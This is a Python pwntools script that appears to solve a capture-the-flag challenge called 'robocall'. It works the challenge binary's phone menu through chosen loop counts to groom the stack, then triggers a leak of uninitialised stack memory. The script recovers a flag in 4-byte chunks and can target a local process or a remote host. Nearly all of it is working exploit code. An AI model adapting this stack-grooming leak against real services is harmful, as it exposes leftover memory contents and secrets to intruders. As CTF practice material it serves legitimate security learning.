#!/usr/bin/env python3
"""robocall solver -- subset-sum over the phone menu's stack-building loops."""
import sys, os, struct
try:
    from pwn import context, process, remote
except ImportError:
    import sys as _s; _s.exit("pwntools not found. Install it, e.g.:\n    pip install --user --break-system-packages pwntools")
context.log_level = "error"

# Each menu loop adds a fixed amount of stack ("coin") and returns to start_position, so the
# depth cancel_plan's leaked int reaches is an additive combination of these. The flag's 4-byte
# chunks are parked at the 13 smallest reachable depths >= FLOOR, so for each chunk we solve a
# subset-sum for the loop counts, then drive the menu to build exactly that depth.
COINS = {                       # name: (stack bytes added, input lines for one iteration)
    "scream": (288,  [b"3", b"5"]),            # start_position: scream at the FTC
    "outage": (1024, [b"1", b"2", b"o"]),      # call -> report a service outage
    "tech":   (1392, [b"1", b"4", b"1", b"o"]),# call -> technical support -> report outage
}
FLOOR, N_CHUNKS = 1024, 13
LEAK_RE = rb'You\'ve entered "(-?\d+)"'

def reachable(limit):
    """depth -> tuple of loop counts (aligned to COINS order) reaching it."""
    vals = [c[0] for c in COINS.values()]
    reach = {0: (0,) * len(vals)}
    for ci, v in enumerate(vals):
        for d in range(v, limit + 1):
            if (d - v) in reach and d not in reach:
                r = list(reach[d - v]); r[ci] += 1; reach[d] = tuple(r)
    return reach

def find_exe():
    for p in ("./robocall", "./.build/robocall"):
        if os.path.exists(p):
            return p
    return "./robocall"

def build_payload(counts):
    lines = [b"42"]                                   # skip the time-wasting
    for ci, name in enumerate(COINS):
        for _ in range(counts[ci]):
            lines += COINS[name][1]
    lines += [b"1", b"6", b"2"]                        # -> other inquiries -> cancel plan
    lines += [b"p", b"a", b"x"]                        # login roleplay
    lines += [b"z", b"z"]                              # abort both prompts -> leak
    return b"\n".join(lines) + b"\n"

def leak(counts, host, port):
    io = remote(host, port) if host else process(find_exe())
    try:
        io.send(build_payload(counts))
        m = io.recvregex(LEAK_RE, capture=True)
    finally:
        io.close()
    return struct.pack("<i", int(m.group(1)))

def solve(host=None, port=None):
    reach = reachable(4000)
    depths = sorted(d for d in reach if d >= FLOOR)[:N_CHUNKS]
    data = b""
    for k, d in enumerate(depths):
        counts = reach[d]
        chunk = leak(counts, host, port)
        data += chunk
        mix = ", ".join(f"{n}x{counts[i]}" for i, n in enumerate(COINS) if counts[i])
        sys.stderr.write(f"[chunk {k:2d}] depth {d:4d}  ({mix:<28}) -> {chunk!r}\n")
    i = data.find(b"sun{"); j = data.find(b"}", i) if i >= 0 else -1
    print((data[i:j+1] if i >= 0 and j >= 0 else data).decode(errors="replace"))

if __name__ == "__main__":
    if len(sys.argv) >= 3:
        solve(sys.argv[1], int(sys.argv[2]))
    else:
        solve()
